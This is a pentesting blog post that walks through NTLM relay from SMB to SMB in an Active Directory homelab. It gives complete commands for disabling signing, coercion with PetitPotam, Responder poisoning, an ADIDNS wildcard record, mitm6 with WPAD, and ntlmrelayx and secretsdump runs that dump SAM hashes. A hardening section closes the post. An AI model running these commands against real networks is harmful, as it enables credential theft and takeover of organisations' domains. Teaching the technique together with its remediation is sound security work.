---
title: "Relay Attack : SMB to SMB"
pubDatetime: 2026-12-17T00:00:00Z
description: "This post follows the Homelab we set up earlier (Homelab 2). This time I'll be covering NTLM relay, and for the practical example we'll use our…"
category: "Active Directory Pentesting"
tags:
  - "Active Directory Pentesting"
  - "Active Directory"
  - "Homelab"
---
## Context : 

This post follows the Homelab we set up earlier (Homelab 2). This time I'll be covering NTLM relay, and for the practical example we'll use our homelab.

This is going to be a series since there's a lot to cover here (SMB to LDAP, MSSQL, RDP...), and for this first one we'll focus on SMB to SMB. We'll start with a quick intro to what NTLM relay even is and why it works, then get into the SMB to SMB relay itself, where we'll see why relaying a machine account is kinda useless and a user is the way to go, and finally a remediation part.


## What is NTLM Relay ? 

Before we relay anything, let's actually understand what NTLM relay is, because once the idea clicks the rest of the post is just details.

When a user (or a machine) authenticates to a service over NTLM, it's a challenge-response thing. Roughly:

1. The client says "hey, I wanna authenticate" (NEGOTIATE).
2. The server replies with a random challenge (a nonce).
3. The client takes that challenge, mixes it with its NT hash, and sends back a response.

The server never sees the password or the hash, it just checks (with the help of the DC) that the response is valid, and if it is, you're in.

**Here's the thing :** 
- The response the client computes isn't tied to who it's talking to. It's built from the challenge and the hash, that's it.
- NTLM doesn't bind the authentication to the server it was actually meant for.
- So if we can get a victim to authenticate to us, we can take those messages and forward them to a completely different server, and that server has no idea the auth was never meant for it.

That's the whole attack. We don't crack the hash, we don't even see it. We just sit in the middle and pass the victim's authentication along to someone else, live, and we come out the other side with a session as them.

<img width="1980" height="705" alt="ntlm-relay-flow" src="https://github.com/user-attachments/assets/93f68ef8-b0a3-4da0-bff0-26370350ca8e" />

**But how do we get the victim to authenticate to us ?**

We don't get to decide when people authenticate ..., so we make them. This is called coercion, and there's a few ways to do it :

- **LLMNR / NBT-NS poisoning** : when a machine tries to resolve a name that DNS doesn't know, it basically shouts on the local network "does anyone know who \\fileserver is ?". With a tool like Responder we answer "yeah that's us", and the victim happily authenticates to us.
- **Coercion tools** : stuff like PetitPotam, PrinterBug, etc. that straight up force a machine to authenticate to whatever host we point it at.

Either way the goal is the same : get that authentication flowing towards our machine so we have something to relay.

**Relay it to what ?**

Once we've got a live authentication in our hands, we can forward it to pretty much anything that speaks NTLM : SMB, LDAP, MSSQL, HTTP, RDP ... and each target unlocks something different. That's exactly why this is a series :)

For this first one we keep it simple : SMB to SMB.


## SMB Signing : 

So we can forward a victim's authentication to another SMB server... but can we always ? Not quite. This is where **SMB signing** comes in, and it's the single most important thing to understand for this attack.

**SMB signing** is an integrity check. When it's on, every single SMB message gets a **signature** attached to it, and that **signature** is computed using **the session key.** The server checks the signature on every packet, and if it doesn't match, the packet gets dropped.

Here's why that completely ruins it for us : **the session key** is derived from the **user's NT hash.** And remember the whole point of relaying : we never had the hash. The victim did all the crypto on their side, we just forwarded the blobs. So we can pass the authentication through and the target might even accept it... but the moment it asks us to sign our next message, we're stuck. We can't compute a signature we don't have the key for.

- So as a Summary : If the target requires SMB signing, the relay is dead. No hash --> no session key --> no valid signature.

<img width="2062" height="937" alt="smb-signing-dark-v4" src="https://github.com/user-attachments/assets/10017317-540b-4bc9-a73a-22d08f3720a7" />

(This is also why relay isn't the same as pass the hash. If we actually had the hash, signing wouldn't stop us. Relay's whole premise is that we don't.)


### So who requires signing ?

This is the part that decides whether a host is even a valid target :

- **Domain Controllers** :  require signing by default. So relaying to a DC over SMB is a no-go, don't even bother.
- **Member servers / workstations** :  historically did not require it by default. They'll sign if the client wants to, but they don't force it. These are our targets.
- **The recent twist** : Windows 11 24H2 and Server 2025 now turn signing on by default for everything. So the free for all we used to have is slowly closing.

For our lab , i already modified the first Workstation so that SMB signing isn't enforced : 


## Finding relayable targets : 

Before relaying anything, we want to know which hosts in the network don't require signing. netexec makes this trivial :

```bash
nxc smb 10.10.10.0/24
```

<img width="2543" height="295" alt="image" src="https://github.com/user-attachments/assets/1337646b-b595-4ff9-8ccd-500790540181" />

In our case the Homelab had 2 Windows 11 24H2 , so the SMB signing is required by default , in most AD environment this is not the case, either they're using an older Build, or they remove it for compatibility issue  let's make it unenforced for the sake of the Demo : 

We can do that using Powershell , open an admin PS session : 

```powershell
Set-SmbServerConfiguration -RequireSecuritySignature $false -Force
```

Then we can verify the SMB configuration by running nxc again : 

<img width="2550" height="255" alt="image" src="https://github.com/user-attachments/assets/73b30209-7d66-43b2-9258-df2e49473544" />

We see that it says Signing:False , so we're good to go . 

( I also ran the same thing on the other WK as well so both have smb signing not required) .


## Relaying a Machine Account :

### If you're Following the Homelab (Workstation to Worskstation Won't Work) : Skip this if you're not following the Homelab . 

**Spoiler:** This will never work :) When I built the lab, I cloned the second machine, so both boxes ended up with the same machine SID. It's not really "authenticating to itself" though they're still two separate hosts. The catch is that since the August 2025 updates, Windows enforces SID uniqueness. So when WK01$ (SID X) authenticates to WK02 (also SID X), the target trips its machine-ID check, logs Event 6167 "partial mismatch in the machine ID" and just rejects the auth. Nothing to do with signing or relay protections — purely the cloned SID. 

Here's MS's own writeup if you wanna read more about this :

```text
https://support.microsoft.com/en-us/servicing/os/windows/docs/2025/10/kerberos-and-ntlm-authentication-failures-due-to-duplicate-sids
```

With that being said, this is the poc : 

Now that both machines are a relayable target, we'll first start by relaying the machine acc of WK01$ to the WK02 .

First we need the tool that will perform the relay, we'll use ntlmrelays from impacket : 

```bash
impacket-ntlmrelayx -smb2support -t smb://10.10.10.80
``` 

<img width="1377" height="842" alt="image" src="https://github.com/user-attachments/assets/bd81a824-0dc8-4438-bc40-f9c67496f729" />

Then we need to make the WK01 machine to authenticate to us , the easiest way is to coerce it using nxc or coercer, which will mainly abuse RPC to force the machine to callback to us , keep in mind when we say that the machine WK01 will authenticate to us , it will authenticate using the machine acc for that machine, which is WK01$ which is not a user account . 

Now we just trigger the coercion : 

```bash
coercer coerce -l 10.10.10.1 -t 10.10.10.60 -u test -p 'Password@123' -d 2sec.local
nxc smb 10.10.10.60 -u '' -p '' -M coerce_plus -o LISTENER=10.10.10.1 METHOD=PetitPotam
```

Unlike with the DC , in an ESC8, we can't trigger the coercion unless we have a valid account, since the DC sometimes exposes the EFSRPC/coercion pipes to unauthenticated callers (the original PetitPotam fame). But on Workstation that's not the case, since a regular workstation does not let an anonymous caller touch those RPC interfaces so we need to authenticate first to force the coercion. 

<img width="2237" height="197" alt="image" src="https://github.com/user-attachments/assets/1a650965-612e-4cf9-9d49-fd6c1f46d276" />

```bash
nxc smb 10.10.10.60 -u 'test' -p 'Password@123' -M coerce_plus -o LISTENER=10.10.10.1 METHOD=PetitPotam
```

<img width="2254" height="473" alt="image" src="https://github.com/user-attachments/assets/e684753b-4eca-410b-ae92-219283967a7e" />

This is expected in the lab tho. 


### General Machine Account Relay : 

Now in a normal scenario , you won't have the same SID issue we had earlier, in this case we're relaying a machine that wasn't cloned, the DC01 in this case : 

```bash
nxc smb 10.10.10.10 -u 'test' -p 'Password@123' -M coerce_plus -o LISTENER=10.10.10.1 METHOD=PetitPotam
```

<img width="2183" height="871" alt="image" src="https://github.com/user-attachments/assets/ff3cca44-14d2-4359-9857-b23843132063" />

We see that we get a connection this time, as the DC01$ machine on the WK02 machine. 

**Now the catch :**

- A machine account is only admin on its own machine, not the other machines :)
- For example even if we relay the DC01$ machine account which is LITERALLY THE Domain Contoller, we still don't have any useful permissions on the WK02 machine.
- That's exactly why relaying a machine account is useless in SMB to SMB, but a machine account can be a goldmine for other attacks like LDAP relay, but that's for a different blog.

**What we can do with it?**

Although we don't have that much privilege on other machines, we can still get something, we can't execute commands yes, but we can still access some shares , of course not the Admin$ nor the C$ share, but sometimes there might be some non default shares that are accessible by all machine accounts so u never know . 

To check the shares, we can use ntlmrelayx once again but with the `-socks` flag . 

```bash
ntlmrelayx -smb2support -t smb://10.10.10.80 -socks
```

<img width="2052" height="513" alt="image" src="https://github.com/user-attachments/assets/15321234-accd-4517-82d8-5d102a052a1b" />

Now we've got the socks connection set up, we can use proxychains to access commands using the session we just got . (i ll explain the ntlmrelayx flags in details later on).

```bash
proxychains smbclientng --no-pass -d 2SEC -u 'DC01$' -H 10.10.10.80
```

<img width="1551" height="870" alt="image" src="https://github.com/user-attachments/assets/19bfc057-58c2-4c58-963f-8d0b6a999cf6" />

As we can see we're not able to access the shares C$ and Admin$ as expected, but we can access the IPC$. Now let's move on to relaying users . 


## Relaying a User Account :


Now when it comes to user accounts, this may vary , since relaying a domain admin will grant us a full dump of the sam and lsa , whereas relaying a user that doesn't have any admin rights on the machine is basically useless. So in a way it's a matter of luck , **"Who is trying to login at that exact moment?"** . 

Now generally if LLMNR and NBTS are used, we will see a bunch of NTLMV2 hashes flying around the network, we can use our Responder in Analyze mode to check if this is the case first, if we confirm it , we setup the relay so that any NTLMV2 that we get, we immediately relay it on a list of targets that don't have SMB Signing . 

Now by default Ntlmrelayx will attempt to dump the SAM if we don't specify any flag . First we'll do it without any flags, then we'll get to the flags in details later on . 

First let's launch our Responder in Analyze mode to see if we have LLMNR in our domain. 

```bash
responder -I virbr-lab -A
```

<img width="1308" height="621" alt="image" src="https://github.com/user-attachments/assets/d9e06281-9ea6-4aec-8501-f6c507a22ff9" />

Perfect, we've see a bunch of LLMNR and NBT-NS requests, which means we can setup our relay server, and wait . For the target we'll put the WK02 (.80) since we already know smb signing is of , but in case we had a bunch of machines , we can put everything in a file and use the -t with and supply the file containing all the IP addresses .

```bash
ntlmrelayx -smb2support -t smb://10.10.10.80 
```

Let's try to trigger the auth by accessing a fake Share that doesn't exist.

<img width="1081" height="486" alt="image" src="https://github.com/user-attachments/assets/a5be9287-f68b-46bf-8a95-2ff74da77793" />

Now this will trigger a connection back to our fake smb server , then we'll relay that NTLMV2 to the WK02 that doesn't have the smb signing and that way we'll be able to dump the sam/lsa . 

<img width="1727" height="850" alt="image" src="https://github.com/user-attachments/assets/0a71996a-6ae6-4b1f-b289-15445f55575c" />

We see that we get the sam of that machine . 

So far we did a bit of a speedrun , we logged into the machine ourselves and typed a fake share to force the auth . But in a real engagement u won't be sitting at the victim's keyboard :) so the real question is : **how does that NTLM auth come to us on its own ?**

There are plenty of ways to get back an NTLMV2 Response, for now i only know 4 categories : 


## What causes the Callback? 


### Accidents : 

This is the Responder game we already played. Windows, when it can't resolve a name through DNS, falls back to broadcasting on LLMNR, NBT-NS and mDNS, basically shouting "does anyone know who fileserver is?" to the whole subnet. We answer "yeah that's me :)", the victim connects and authenticates. And you don't need anyone to mistype anything, this happens on its own all day long:

- mapped drives reconnecting at logon to a server that got renamed or decommissioned
- logon scripts pointing at a dead host
- WPAD every Windows box auto-hunts for a proxy by looking up wpad, and if it's not in DNS, guess who answers
- just general typos and stale shortcuts flying around a messy network

So in practice we start Responder, and let it run until we get some hashes :) 

For example someones tries accessing the share of the DC01, but instead of DC01 he typed DC10 or something else that is a typo : 

<img width="974" height="619" alt="image" src="https://github.com/user-attachments/assets/45fc40b6-13de-412d-87e7-5897b93336b3" />

The best part is he doesn't even need to authenticate, back on our Responder we see that we catch his NTLMV2 response that way . 

<img width="1695" height="468" alt="image" src="https://github.com/user-attachments/assets/ca52c4b9-9c72-4c4d-a6de-f6d0bcf989e0" />


### Abusing DNS and IPV6 : 

#### DNS Wildcard

Any authed user can add (not overwrite) a DNS node, so we add a * wildcard --> every name that doesn't already exist resolves to us, through real DNS.

<img width="1937" height="1625" alt="adidns-flow" src="https://github.com/user-attachments/assets/3eb0fb7a-6e24-4d61-94b8-e9066ed62f5a" />

**1/ First We add the Wildcard record :**

```bash
dnstool.py -u '2sec.local\test' -p 'Password@123' --action add --record '*' --data 10.10.10.1 --type A 10.10.10.10

# From A windows Joined Box , we can use PowerMad : 
Import-Module .\Powermad.ps1
New-ADIDNSNode -Node * -Data 10.10.10.1
``` 

<img width="1857" height="363" alt="image" src="https://github.com/user-attachments/assets/cd6e1c20-fc12-4c10-9105-f1137267110e" />

**2/ We Verify it works**

```bash
dnstool.py -u '2sec.local\test' -p 'Password@123' --action query --record '*' 10.10.10.10
# Or : 
nslookup thishostdoesnotexist.2sec.local 10.10.10.10 
```

<img width="1823" height="804" alt="image" src="https://github.com/user-attachments/assets/bb1b9ba0-ad7f-4560-b022-da85f35ed21e" />

This will work even with LLMNR and NBTS disabled. 

**3/ We wait for the auth**

First we disable the LLMNR and NTBS 

<img width="1340" height="399" alt="image" src="https://github.com/user-attachments/assets/c8f5b86c-2666-4ee7-a08a-76d8dc081d95" />

From there we launch our responder : 

```bash
responder -I virbr-lab
```

From there we wait , say someone tried to access something and somehow mistyped it, the wildcard will resolve back to us :) 

<img width="754" height="304" alt="image" src="https://github.com/user-attachments/assets/246ab939-7159-4821-ae92-9aa96716eb88" />

All he needs to do is type the path the moment Explorer tries to autocomplete the shares , it opens an SMB connection and we catch the NTLMv2 , no Enter needed :)

<img width="1361" height="569" alt="image" src="https://github.com/user-attachments/assets/f7b0956e-e298-45db-93b3-b5d33d822ac7" />

**4/ Cleanup after :)**

```bash
dnstool.py -u '2sec.local\test' -p 'Password@123' --action remove --record '*' --data 10.10.10.1 --type A 10.10.10.10

# Cleanup from PS: 
Remove-ADIDNSNode -Node *
```

<img width="1913" height="316" alt="image" src="https://github.com/user-attachments/assets/1e4dd711-49f4-4959-a883-1a08f88b9cd8" />


#### IPV6 Abuse : 

This one's a different thing from poisoning. We're not waiting for someone to mistype anything, we straight up hijack **name resolution for the whole subnet**. And it all comes down to one lazy default nobody thinks about: **IPv6**.

Here's the thing : every modern Windows box ships with IPv6 enabled and preferred over IPv4. But almost no internal network actually uses IPv6, which means no one set up a DHCPv6 server. So all day long, these Windows machines are basically shouting **"hey, is there an IPv6 router out there? anyone wanna give me an IPv6 config?"** into the void, and nothing ever answers.

That's the gap mitm6 abuses. We answer those DHCPv6 requests, and when we do, we hand the victim two things:

- 1/ an IPv6 address (so now it can talk IPv6), and
- 2/ **ourselves as its DNS server.**

And since Windows prefers **IPv6**, the victim now sends its DNS queries to us. 

From there we selectively answer, the big prize being WPAD : every Windows box auto-hunts for a proxy config, so we answer that lookup, feed it a wpad.dat that says **"route all your web traffic through me,"** and the moment it makes any HTTP request, its NTLM auth comes flying to us, which we relay onward. No LLMNR, no broadcast, no typos needed, it just works because IPv6 was sitting there enabled and ignored.

<img width="1937" height="1625" alt="mitm6-flow" src="https://github.com/user-attachments/assets/6db412a8-973f-42b4-9d34-c6f450abee91" />

**1/ Frist we start our mitm6 (Our Rogue DHCP Server) :**

```bash
mitm6 -d 2sec.local -i virbr-lab
```

<img width="1551" height="394" alt="image" src="https://github.com/user-attachments/assets/425f0858-a44a-46b8-a282-5bbf48f2c5f1" />

mitm6 is now sitting on the wire as a rogue DHCPv6 server , just listening . Every Windows box on the subnet keeps asking "anyone got an IPv6 config for me ?" on its own , all day . The second DC01 or WKS01 asks , mitm6 answers and hands it two things :

- An IPv6 address , and us as its DNS server .
- And us as its DNS server .

From this point on , WKS01 sends all its DNS queries to us , the juicy one being the automatic wpad lookup . 

So right now we own the victim's name resolution , but notice we haven't caught anything yet , mitm6 only spoofs the DNS answer ("wpad is me") , it doesn't actually serve the file or grab any auth . That's the second half of the setup .

**2/ Fire the Relay :**

```bash
impacket-ntlmrelayx -6 -smb2support -t smb://10.10.10.80 -wh wpad.2sec.local -socks
```

*Quick Explanation :*

-6 --> listen on IPv6 (that's where the victims will reach us now)
-t smb://10.10.10.80 --> our signing-off target , WK02
-wh wpad.2sec.local --> the WPAD hostname we serve ; mitm6 resolves it to us , the victim grabs our wpad.dat , and its HTTP auth lands here
-socks --> park the session (drop this if u just want the auto SAM dump)

<img width="1781" height="569" alt="image" src="https://github.com/user-attachments/assets/5f8101ca-9a15-47ac-b58a-c1d1633552cd" />

Now the trap is fully set . **mitm6 (terminal 1)** feeds victims to us by owning their **DNS** , and **ntlmrelayx (terminal 2)** is the part that actually serves the **wpad.dat** , prompts for authentication , and relays whatever it catches to **WK02** . One half lures , the other half catches and forwards . Now we just wait .


**3/ The victim walks in :**

We don't touch anything , it all fires on its own . Here's the full chain the moment WKS01 does its next WPAD lookup (logon , or just the periodic WinHTTP check) :

1. **WKS01** asks "where is wpad.2sec.local ?" --> **mitm6** answers **"that's me"**
2. **WKS01** fetches **http://wpad.2sec.local/wpad.dat** from **ntlmrelayx** --> we hand it a proxy config that says **"route all your web traffic through me"**
3. **WKS01** makes a web request through its new "proxy" (us) --> we reply **407 , authenticate please**
4. Windows auto-sends the logged-in user's **NTLM** to its trusted proxy , no prompt , no click
5. **ntlmrelayx** takes that auth and relays it straight to **WK02** over **SMB**

And since the user logged into WKS01 is a Domain Admin (local admin on CA01) , the relay lands and dumps the SAM :)

Either a user is browsing normally : 

<img width="969" height="581" alt="image" src="https://github.com/user-attachments/assets/c3cb6ca8-882b-4a0a-9afe-51785b20b7d1" />

Or once the machine reboots the machine account will be relayed automatically : 

<img width="1944" height="1198" alt="image" src="https://github.com/user-attachments/assets/e0aac734-d3aa-41be-8810-0b9be6469dac" />

**mitm6** catches the machine account automatically at logon:  grabbing an actual user is luck-of-the-draw and depends on user activity which is exactly why mitm6's real payoff is LDAP (machine-account delegation), not SMB."

Now on the WKS01, if the logged in user makes a typo :  

<img width="819" height="390" alt="image" src="https://github.com/user-attachments/assets/7c0144f4-cf28-48a9-8e70-fa8c14ef198a" />

We'll get the NTLMV2 hash that will be relayed to the CA01 machine :

<img width="1683" height="367" alt="image" src="https://github.com/user-attachments/assets/3cc0b994-e444-4c54-8a3e-d6e65bd3cad4" />

If we check ntlmrelayx we see that we got admin rights this time : 

<img width="1597" height="825" alt="image" src="https://github.com/user-attachments/assets/61094142-038b-4188-936b-cfe90eba48e3" />

That's how we abuse IPV6 to coerce .

Now let's move into the impacket-ntlmrelayx tool : 


## Impacket-ntlmrelayx deep dive : 

ntlmrelayx is the relay engine. Responder/mitm6/ADIDNS get the victim to authenticate to you; ntlmrelayx is what takes that authentication and replays it to a target. It stands up listeners (SMB, HTTP, WCF, RAW) on your box, waits for an inbound auth, and forwards it.


### Picking the target : 

```bash
# one target
impacket-ntlmrelayx -t smb://10.10.10.20 -smb2support

# a list (one target per line, same scheme syntax)
impacket-ntlmrelayx -tf targets.txt -smb2support
```

The scheme in front of the target decides the protocol you relay into, and it does not have to match how the auth came in (that's the whole cross-protocol game):


- **-tf targets.txt + -w** --> watch the file and pick up new targets you add on the fly.
- **-smb2support** --> always include it, SMB2/3 negotiation.
- If no scheme is given it assumes **smb://.**


### The Listeners :

By default it serves SMB and HTTP (and WCF/RAW). When you're also running Responder, you'll clash on port 445/80, so turn off the servers you don't need:

```bash
--no-http-server      # drop the HTTP listener
--no-smb-server       # drop the SMB listener
--no-wcf-server
--no-raw-server
--smb-port 445        # change ports if needed
--http-port 80
-ip 10.10.10.1        # bind the listeners to a specific interface
-6                    # listen on IPv6 (pair this with mitm6)
```

*Keep in mind*: **Responder** owns poisoning, **ntlmrelayx** owns the relay. If you let Responder answer SMB and ntlmrelayx also bind 445, they won't work together. Either Responder captures or ntlmrelayx relays, not both on the same port.


### What happens on a successful SMB relay? 

If the relayed account is local admin on the target, the default action dumps the SAM. You can change what it does:

```bash
-c 'whoami'                 # run a custom command on the target
-e /path/payload.exe        # upload and run an executable
-i                          # interactive SMB shell (connect to 127.0.0.1:11000+)
--no-dump                   # don't auto-dump the SAM
--enum-local-admins         # list local admins on the target
-l loot/                    # where loot gets written
```

So the minimal "relay and dump" we ran in the lab:

```bash
impacket-ntlmrelayx -t smb://10.10.10.20 -smb2support
``` 

The victim authenticates --> if admin on .20 --> SAM hashes land in the console


### SOCKS : the one to actually remember : 

Instead of firing a single action the moment auth lands, -socks keeps every relayed session alive and exposes them through a SOCKS proxy. You browse the sessions later with your own tools, no need to catch the timing.

```bash
impacket-ntlmrelayx -tf targets.txt -smb2support -socks
```

Once we get a successful login : 

<img width="1631" height="296" alt="image" src="https://github.com/user-attachments/assets/a53e6c54-7d9d-458d-8b36-0f97ddfb6dbd" />

We see that we have Status Admin True, now from here we just use proxychains to execute commands as the user we're relaying, in this case let's dump the SAM : 

```bash
proxychains impacket-secretsdump -no-pass 2SEC/Administrateur@10.10.10.60
```

<img width="1627" height="714" alt="image" src="https://github.com/user-attachments/assets/eee244d5-05d5-43fa-8947-924244668290" />


### Where it goes next? 

Everything above relays **SMB** into **SMB**. But the scheme up front can be **ldap://**, **http://** or **mssql://** instead, and that's where it stops being **"dump a SAM"** and starts being **"own the domain"** : **DCSync** rights over **LDAP**, a certificate over **ADCS web enrollment (ESC8)**, **RBCD**, and much more. 

But that's its own post. For now, SMB to SMB is enough for this one . 

<img width="1937" height="1281" alt="relay-schemes" src="https://github.com/user-attachments/assets/2bf9603c-ddd9-4bb5-94f2-17df44ce74f6" />

## Remediation : 

For the remediation , the most straight forward step is to enable SMB signing on the machines, since the whole post stands on `signing:False` Flip it and the relay is gone.

Either we can do it from the GPO (the domain GPO , since domain GPO will always override the local policy), the domain GPO lives in the DC (AD + SYSVOL) : 

On DC01, open gpmc.msc (Group Policy Management Console).

Either edit an existing GPO or right-click the domain/OU --> Create a GPO here and link it, then Edit it and set the signing options under :

<img width="991" height="585" alt="image" src="https://github.com/user-attachments/assets/d2e16fd4-57fc-48c4-bda8-ea0554e5c70e" />

Once created, right click on it and then modify it : 

```text
Configuration ordinateur
    └─ Stratégies
       └─ Paramètres Windows
          └─ Paramètres de sécurité
             └─ Stratégies locales
                └─ Options de sécurité
```

 <img width="1022" height="583" alt="image" src="https://github.com/user-attachments/assets/a45bf0d8-c379-4921-becc-9ad801fc3ba2" />

Then we look for the one that signs all traffic always : 

<img width="1032" height="615" alt="image" src="https://github.com/user-attachments/assets/640c38c3-f8c2-408c-b1c5-9e88dbef4093" />

Then we enable it , from there we update the GPO : 

```powershell
gpupdate /force
```

Once we run the `update` on the host , the smb signing will be enforced from now on : 

<img width="2269" height="221" alt="image" src="https://github.com/user-attachments/assets/d574f8f1-83e6-4bad-80bf-41c98693e1f0" />

Of course there are other remediation, in case you had to keep smb signing on : 

- **Disable LLMNR / NBT-NS / mDNS** --> kills the broadcast poisoning (Responder)
- **Disable WPAD + harden IPv6 (DHCPv6/RA guard, or block IPv6 if unused)** --> kills mitm6
- **ADIDNS** --> can't fully disable (authed users can add records), so monitor for wildcard records + alert on it
- **Tiering / don't let Domain Admins log into workstations** --> even a successful relay grabs nothing juicy
- **Push toward Kerberos / disable NTLM where you can** --> the long game

But we'll go into details about them in other blogs since for this one the main one is just to enforce the smb signing . 
